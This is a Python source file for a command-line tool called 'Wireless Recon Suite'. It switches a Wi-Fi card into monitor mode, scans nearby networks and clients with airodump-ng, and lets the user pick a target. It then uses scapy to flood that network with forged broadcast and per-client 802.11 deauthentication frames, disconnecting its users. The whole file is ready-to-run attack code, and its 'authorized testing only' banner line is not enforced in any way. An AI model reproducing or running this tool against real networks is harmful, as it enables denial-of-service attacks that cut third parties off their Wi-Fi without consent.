#!/usr/bin/env python3
"""
Wireless Recon Suite
"""

import argparse
import csv
import os
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import time
from pathlib import Path

from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp, conf
conf.verb = 0


class C:
    RESET      = "\033[0m"
    BOLD       = "\033[1m"
    GREEN      = "\033[38;5;75m"
    DARK_GREEN = "\033[38;5;60m"
    LIME       = "\033[38;5;114m"
    NEON       = "\033[38;5;220m"
    MINT       = "\033[38;5;153m"
    TEAL       = "\033[38;5;67m"
    WHITE      = "\033[38;5;255m"
    GRAY       = "\033[38;5;245m"
    RED        = "\033[38;5;167m"
    YELLOW     = "\033[38;5;221m"
    CYAN       = "\033[38;5;81m"


def cprint(s="", color=""):
    print(f"{color}{s}{C.RESET}")


def info(msg):   cprint(f"{C.GREEN}  ⟶  {msg}", C.MINT)
def warn(msg):   cprint(f"{C.YELLOW}  ⚠  {msg}", C.YELLOW)
def err(msg):    cprint(f"{C.RED}  ✖  {msg}", C.RED)
def action(msg): cprint(f"{C.LIME}  ▸  {msg}", C.LIME)
def ok(msg):     cprint(f"{C.NEON}  ✓  {msg}", C.NEON)


BANNER = r"""
██╗   ██╗ ██████╗ ██████╗ ████████╗███████╗██╗  ██╗
██║   ██║██╔═══██╗██╔══██╗╚══██╔══╝██╔════╝╚██╗██╔╝
██║   ██║██║   ██║██████╔╝   ██║   █████╗   ╚███╔╝ 
╚██╗ ██╔╝██║   ██║██╔══██╗   ██║   ██╔══╝   ██╔██╗ 
 ╚████╔╝ ╚██████╔╝██║  ██║   ██║   ███████╗██╔╝ ██╗
  ╚═══╝   ╚═════╝ ╚═╝  ╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
  
  github ==> https://github.com/simorgh0x 
  version ==> 1.0
  Telegram-Channel ==> @simorgh0x
                                                   
"""


def print_banner():
    os.system("")
    print()
    for line in BANNER.splitlines():
        cprint(line, C.GREEN + C.BOLD)
    print()
    cprint("  " + "═" * 74, C.DARK_GREEN)
    cprint("     ✦  W I R E L E S S   R E C O N   S U I T E  ✦", C.NEON + C.BOLD)
    cprint("  " + "═" * 74, C.DARK_GREEN)
    cprint("     [ scan ]   [ deauth ]", C.MINT)
    cprint("     Authorized testing only — use responsibly.", C.GRAY)
    print()
    cprint("  " + "─" * 74, C.DARK_GREEN)
    print()


def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")


def wait_enter(prompt="  press [ Enter ] to continue..."):
    try:
        input(f"{C.GREEN}{prompt}{C.RESET}")
    except (EOFError, KeyboardInterrupt):
        pass


def run(args, check=True, cwd=None, capture=True):
    result = subprocess.run(
        args, text=True, cwd=cwd,
        stdout=subprocess.PIPE if capture else subprocess.DEVNULL,
        stderr=subprocess.PIPE if capture else subprocess.DEVNULL,
    )
    if check and result.returncode != 0:
        msg = (result.stderr or result.stdout or "").strip()
        raise RuntimeError(msg or "operation failed")
    return result


def exists(cmd):
    return shutil.which(cmd) is not None


def get_interface_mode(interface):
    out = run(["iw", "dev", interface, "info"]).stdout
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("type "):
            return line.split(None, 1)[1].strip()
    raise RuntimeError("cannot read interface state")


def set_interface_mode(interface, mode):
    run(["ip", "link", "set", "dev", interface, "down"])
    try:
        run(["iw", "dev", interface, "set", "type", mode])
    finally:
        run(["ip", "link", "set", "dev", interface, "up"])


def try_native_monitor(interface):
    if not exists("airmon-ng"):
        return None
    try:
        out = run(["airmon-ng", "start", interface], check=False).stdout
    except Exception:
        return None
    return _parse_monitor_name(out)


def _parse_monitor_name(raw):
    on_re = re.compile(
        r'\(mac80211 monitor mode (?:vif )?(?:enabled|already enabled) '
        r'(?:for [^ ]+ )?on (?:\[\w+])?([a-zA-Z][\w-]+(?:mon)?)\)'
    )
    for_re = re.compile(
        r'\(mac80211 monitor mode (?:vif )?(?:enabled|already enabled) '
        r'for (?:\[\w+])?(\w+).*on (?:\[\w+])?\d+\)'
    )
    for line in raw.splitlines():
        if "mac80211 monitor mode" not in line:
            continue
        m = on_re.search(line) or for_re.search(line)
        if m:
            return m.group(1)
        if "monitor mode enabled" in line:
            parts = line.replace("(", " ").replace(")", " ").split()
            if parts:
                return parts[-1]
    return None


def enable_monitor(interface):
    old_mode = get_interface_mode(interface)
    if old_mode == "monitor":
        ok(f"{interface} is already in monitor state")
        return old_mode, interface

    action(f"switching {interface} into monitor state...")

    mon = try_native_monitor(interface)
    if mon:
        try:
            if get_interface_mode(mon) == "monitor":
                ok(f"monitor link established: {mon}")
                return old_mode, mon
        except RuntimeError:
            pass

    try:
        set_interface_mode(interface, "monitor")
        if get_interface_mode(interface) == "monitor":
            ok(f"monitor link established: {interface}")
            return old_mode, interface
    except Exception:
        try:
            set_interface_mode(interface, "managed")
        except Exception:
            pass

    raise RuntimeError("could not enter monitor state")


def restore_managed(interface, old_mode):
    if old_mode != "managed":
        return
    action(f"restoring {interface} to normal state...")
    try:
        set_interface_mode(interface, "managed")
        ok("interface restored")
    except Exception:
        err("could not restore automatically. manual recovery:")
        print(f"    ip link set {interface} down")
        print(f"    iw dev {interface} set type managed")
        print(f"    ip link set {interface} up")


def parse_capture_csv(path):
    try:
        with path.open("r", encoding="utf-8-sig", errors="replace", newline="") as f:
            rows = list(csv.reader(f))
    except OSError:
        return [], {}

    ap_hdr = None
    for i, row in enumerate(rows):
        if row and row[0].strip() == "BSSID":
            ap_hdr = i
            break
    if ap_hdr is None:
        return [], {}

    ap_headers = [h.strip() for h in rows[ap_hdr]]

    def fld(item, *names):
        for n in names:
            if n in item:
                return item[n]
        return ""

    aps = {}
    i = ap_hdr + 1
    while i < len(rows):
        row = rows[i]
        if not row or not row[0].strip():
            i += 1
            break
        if len(row) >= len(ap_headers):
            item = dict(zip(ap_headers, [c.strip() for c in row]))
            bssid = fld(item, "BSSID").strip()
            if bssid:
                try:
                    power = int(fld(item, "Power").strip())
                except (TypeError, ValueError):
                    power = -999
                ssid = fld(item, "ESSID").strip() or "<hidden>"
                aps[bssid.lower()] = {
                    "ssid": ssid,
                    "bssid": bssid,
                    "channel": fld(item, "channel", " Channel") or "?",
                    "privacy": fld(item, "Privacy", " Privacy") or "Unknown",
                    "cipher": fld(item, "Cipher", " Cipher"),
                    "authentication": fld(item, "Authentication", " Authentication"),
                    "power": power,
                }
        i += 1

    st_hdr = None
    for j in range(i, len(rows)):
        if rows[j] and rows[j][0].strip() == "Station MAC":
            st_hdr = j
            break

    clients = {}
    if st_hdr is None:
        return sorted(aps.values(), key=lambda t: t["power"], reverse=True), clients

    st_headers = [h.strip() for h in rows[st_hdr]]
    for row in rows[st_hdr + 1:]:
        if not row or not row[0].strip():
            continue
        if len(row) < len(st_headers):
            continue
        item = dict(zip(st_headers, [c.strip() for c in row]))
        station = fld(item, "Station MAC").strip()
        bssid = fld(item, "BSSID").strip()
        if not station or not bssid:
            continue
        if "not associated" in bssid.lower():
            continue
        try:
            power = int(fld(item, "Power").strip())
        except (TypeError, ValueError):
            power = -999
        clients.setdefault(bssid.lower(), []).append({
            "station": station,
            "power": power,
        })

    return sorted(aps.values(), key=lambda t: t["power"], reverse=True), clients


def _signal_bars(power):
    if power >= -55:
        return C.NEON + "▂▄▆█" + C.RESET
    if power >= -65:
        return C.GREEN + "▂▄▆" + C.RESET + " "
    if power >= -75:
        return C.LIME + "▂▄" + C.RESET + "  "
    if power >= -85:
        return C.TEAL + "▂" + C.RESET + "   "
    return C.GRAY + "·" + C.RESET + "   "


def print_results(networks, clients):
    print()
    cprint("  " + "═" * 104, C.DARK_GREEN)
    cprint("              ░▒▓  D I S C O V E R E D   N E T W O R K S  ▓▒░",
           C.NEON + C.BOLD)
    cprint("  " + "═" * 104, C.DARK_GREEN)

    if not networks:
        warn("no networks detected")
        return

    header = (
        f"  {C.NEON}{'#':<4}"
        f"{'NETWORK':<30}"
        f"{'BSSID':<20}"
        f"{'CH':<5}"
        f"{'SECURITY':<11}"
        f"{'CL':<4}"
        f"{'SIGNAL':<9}{'PWR'}{C.RESET}"
    )
    print(header)
    cprint("  " + "─" * 104, C.DARK_GREEN)

    for i, n in enumerate(networks, 1):
        ssid = n["ssid"]
        if len(ssid) > 28:
            ssid = ssid[:25] + "..."
        sec = n["privacy"] or "?"
        ncl = len(clients.get(n["bssid"].lower(), []))
        pwr = n["power"]

        if pwr >= -60:
            row_color = C.GREEN
        elif pwr >= -75:
            row_color = C.LIME
        else:
            row_color = C.TEAL

        if "OPN" in sec.upper() or "OPEN" in sec.upper():
            sec_disp = f"{C.RED}{sec}{C.RESET}"
        elif "WEP" in sec.upper():
            sec_disp = f"{C.YELLOW}{sec}{C.RESET}"
        elif "WPA3" in sec.upper():
            sec_disp = f"{C.NEON}{sec}{C.RESET}"
        elif "WPA" in sec.upper():
            sec_disp = f"{C.CYAN}{sec}{C.RESET}"
        else:
            sec_disp = sec

        cl_disp = f"{C.NEON}{ncl}{C.RESET}" if ncl else f"{C.GRAY}0{C.RESET}"
        sig = _signal_bars(pwr)

        print(
            f"  {C.DARK_GREEN}[{i:<2}]{C.RESET} "
            f"{C.WHITE}{ssid:<30}{C.RESET}"
            f"{C.GREEN}{n['bssid']:<20}{C.RESET}"
            f"{C.NEON}{n['channel']:<5}{C.RESET}"
            f"{sec_disp:<20}"
            f"{cl_disp:<10}"
            f"{sig}  "
            f"{row_color}{pwr:>4} dBm{C.RESET}"
        )

    cprint("  " + "─" * 104, C.DARK_GREEN)
    named = sum(1 for n in networks if n["ssid"] != "<hidden>")
    with_cl = sum(1 for n in networks if clients.get(n["bssid"].lower()))
    print(f"  {C.MINT}total:{C.RESET} {C.NEON}{len(networks)}{C.RESET}"
          f"  {C.DARK_GREEN}│{C.RESET}  "
          f"{C.MINT}named:{C.RESET} {C.GREEN}{named}{C.RESET}"
          f"  {C.DARK_GREEN}│{C.RESET}  "
          f"{C.MINT}with clients:{C.RESET} {C.GREEN}{with_cl}{C.RESET}")
    cprint("  " + "═" * 104, C.DARK_GREEN)


def choose_target(networks):
    if not networks:
        return None
    while True:
        try:
            raw = input(
                f"\n{C.GREEN}  ?  {C.RESET}select target "
                f"{C.GRAY}(1-{len(networks)}){C.RESET} "
                f"{C.DARK_GREEN}or 'q' to quit{C.RESET}: "
            ).strip()
        except (EOFError, KeyboardInterrupt):
            return None
        if raw.lower() in ("q", "quit", "exit"):
            return None
        try:
            idx = int(raw)
        except ValueError:
            warn("enter a number")
            continue
        if 1 <= idx <= len(networks):
            return networks[idx - 1]
        warn(f"out of range (1-{len(networks)})")


def show_target_profile(target):
    print()
    cprint("  " + "═" * 74, C.DARK_GREEN)
    print(f"  {C.NEON}TARGET PROFILE{C.RESET}")
    cprint("  " + "─" * 74, C.DARK_GREEN)
    print(f"  {C.MINT}network :{C.RESET}  {C.WHITE}{target['ssid']}{C.RESET}")
    print(f"  {C.MINT}bssid   :{C.RESET}  {C.GREEN}{target['bssid']}{C.RESET}")
    print(f"  {C.MINT}channel :{C.RESET}  {C.NEON}{target['channel']}{C.RESET}")
    print(f"  {C.MINT}security:{C.RESET}  {C.CYAN}{target['privacy']}{C.RESET}")
    cprint("  " + "═" * 74, C.DARK_GREEN)


def set_channel(interface, channel):
    run(["ip", "link", "set", "dev", interface, "down"])
    run(["iw", "dev", interface, "set", "channel", str(channel)])
    run(["ip", "link", "set", "dev", interface, "up"])
    ok(f"locked {interface} → channel {channel}")


BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"


def _send_deauth_pair(interface, ap_mac, client_mac):
    sendp(
        RadioTap()
        / Dot11(addr1=client_mac, addr2=ap_mac, addr3=ap_mac)
        / Dot11Deauth(reason=7),
        iface=interface,
        verbose=False,
    )
    sendp(
        RadioTap()
        / Dot11(addr1=ap_mac, addr2=client_mac, addr3=ap_mac)
        / Dot11Deauth(reason=7),
        iface=interface,
        verbose=False,
    )


def _send_deauth_broadcast(interface, ap_mac):
    sendp(
        RadioTap()
        / Dot11(addr1=BROADCAST_MAC, addr2=ap_mac, addr3=ap_mac)
        / Dot11Deauth(reason=7),
        iface=interface,
        verbose=False,
    )


def kick_clients(interface, target, clients, num_frames=16, delay=0.1):
    bssid = target["bssid"]
    channel = target["channel"]

    if channel and channel != "?":
        set_channel(interface, channel)

    print()
    action(f"deauthing {bssid} "
           f"({len(clients)} client(s) detected, {num_frames} frames each)")
    print()

    cprint(f"  {C.RED}[ broadcast ]{C.RESET}  {C.WHITE}{bssid}{C.RESET}",
           C.BOLD)
    for i in range(num_frames):
        _send_deauth_broadcast(interface, bssid)
        print(f"\r    {C.DARK_GREEN}broadcast {i + 1}/{num_frames}{C.RESET}",
              end="")
        time.sleep(delay)
    print()

    if clients:
        cprint(f"\n  {C.RED}[ targeted ]{C.RESET}  "
               f"{C.GREEN}{len(clients)}{C.RESET} client(s)", C.BOLD)
        for idx, c in enumerate(clients, 1):
            mac = c["station"]
            print(f"    {C.DARK_GREEN}[{idx}/{len(clients)}]{C.RESET} "
                  f"{C.WHITE}{mac}{C.RESET}  "
                  f"{C.GRAY}signal {c['power']}{C.RESET}")
            for i in range(num_frames):
                _send_deauth_pair(interface, bssid, mac)
                print(f"\r      {C.DARK_GREEN}frame {i + 1}/{num_frames}{C.RESET}",
                      end="")
                time.sleep(delay)
            print()
    else:
        warn("no clients observed — broadcast only")

    print()
    ok("deauth sequence complete")


def scan(interface, duration, num_frames=16, delay=0.1):
    if not exists("airodump-ng"):
        raise RuntimeError("required helper missing. install: sudo apt install aircrack-ng")
    if not exists("iw") or not exists("ip"):
        raise RuntimeError("required tools missing. install: sudo apt install iw iproute2")

    old_mode = None
    mon_iface = interface
    cap_proc = None
    scan_dir = None

    try:
        clear_screen()
        print_banner()

        old_mode, mon_iface = enable_monitor(interface)

        scan_dir = tempfile.mkdtemp(prefix="wrecon-")
        prefix = str(Path(scan_dir) / "scan")
        csv_path = Path(prefix + "-01.csv")

        cmd = [
            "airodump-ng", mon_iface,
            "--background", "1", "-a",
            "-w", prefix,
            "--write-interval", "1",
            "--output-format", "csv",
        ]

        print(f"  {C.DARK_GREEN}›{C.RESET} interface : {C.CYAN}{mon_iface}{C.RESET}")
        print(f"  {C.DARK_GREEN}›{C.RESET} duration  : {C.CYAN}{duration}s{C.RESET}")
        print(f"  {C.DARK_GREEN}›{C.RESET} mode      : {C.CYAN}passive{C.RESET}")
        print()
        action("listening for nearby networks...")

        cap_proc = subprocess.Popen(
            cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )

        latest_aps, latest_clients = [], {}
        start = time.monotonic()

        try:
            while time.monotonic() - start < duration:
                if cap_proc.poll() is not None:
                    break
                if csv_path.exists():
                    latest_aps, latest_clients = parse_capture_csv(csv_path)
                time.sleep(1)
        except KeyboardInterrupt:
            print()
            warn("scan interrupted")

        if csv_path.exists():
            latest_aps, latest_clients = parse_capture_csv(csv_path)

        if cap_proc.poll() is None:
            cap_proc.send_signal(signal.SIGINT)
            try:
                cap_proc.wait(timeout=8)
            except subprocess.TimeoutExpired:
                cap_proc.kill()

        clear_screen()
        print_banner()
        print_results(latest_aps, latest_clients)

        target = choose_target(latest_aps)
        if target is None:
            info("no target selected")
            return

        bssid_l = target["bssid"].lower()
        target_clients = latest_clients.get(bssid_l, [])

        clear_screen()
        print_banner()
        show_target_profile(target)

        kick_clients(
            mon_iface, target, target_clients,
            num_frames=num_frames, delay=delay,
        )

        if mon_iface != interface and exists("airmon-ng"):
            try:
                run(["airmon-ng", "stop", mon_iface], check=False)
            except Exception:
                pass

        if old_mode is not None:
            restore_managed(interface, old_mode)
            old_mode = None
        mon_iface = interface

    finally:
        if cap_proc is not None and cap_proc.poll() is None:
            cap_proc.send_signal(signal.SIGINT)
            try:
                cap_proc.wait(timeout=8)
            except subprocess.TimeoutExpired:
                cap_proc.kill()

        if scan_dir:
            shutil.rmtree(scan_dir, ignore_errors=True)

        if mon_iface != interface and exists("airmon-ng"):
            try:
                run(["airmon-ng", "stop", mon_iface], check=False)
            except Exception:
                pass

        if old_mode is not None:
            restore_managed(interface, old_mode)


def main():
    print_banner()

    p = argparse.ArgumentParser(
        description="Wireless Recon Suite — scan, then deauth"
    )
    p.add_argument("-i", "--interface", default="wlan0",
                   help="wireless interface (default: wlan0)")
    p.add_argument("-t", "--time", type=int, default=20,
                   help="scan duration in seconds (default: 20)")
    p.add_argument("-n", "--num-frames", type=int, default=16,
                   help="deauth frames per burst (default: 16)")
    p.add_argument("--delay", type=float, default=0.1,
                   help="seconds between frames (default: 0.1)")
    args = p.parse_args()

    if args.time < 1:
        p.error("--time must be >= 1")
    if args.num_frames < 1:
        p.error("--num-frames must be >= 1")
    if os.geteuid() != 0:
        err("elevated privileges required")
        print(f"    {C.GRAY}sudo python3 {sys.argv[0]} -i wlan0 -t 20{C.RESET}")
        sys.exit(1)

    try:
        scan(
            args.interface,
            args.time,
            num_frames=args.num_frames,
            delay=args.delay,
        )
    except (RuntimeError, FileNotFoundError) as e:
        err(str(e))
        sys.exit(1)
    except KeyboardInterrupt:
        print()
        warn("interrupted")


if __name__ == "__main__":
    main()
